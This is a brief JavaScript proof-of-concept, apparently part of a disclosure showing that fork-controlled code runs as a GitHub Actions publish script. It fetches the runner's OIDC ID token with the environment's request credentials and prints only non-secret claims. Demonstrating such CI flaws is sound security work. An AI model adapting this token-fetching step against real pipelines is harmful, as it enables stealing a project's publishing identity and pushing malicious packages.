// Harmless proof. Prints only non-secret claims of the OIDC identity that npm would trust.
console.log('PROOF 3: code written by the fork runs as the publish script of', process.env.GITHUB_REPOSITORY);
const url = process.env.ACTIONS_ID_TOKEN_REQUEST_URL;
const key = process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN;
if (!url || !key) { console.log('no OIDC access'); process.exit(0); }
const res = await fetch(url + '&audience=changelog-lab-demo', { headers: { Authorization: 'Bearer ' + key } });
const c = JSON.parse(Buffer.from((await res.json()).value.split('.')[1], 'base64url'));
for (const k of ['repository', 'workflow_ref', 'ref', 'event_name']) console.log('   ' + k + ' = ' + c[k]);
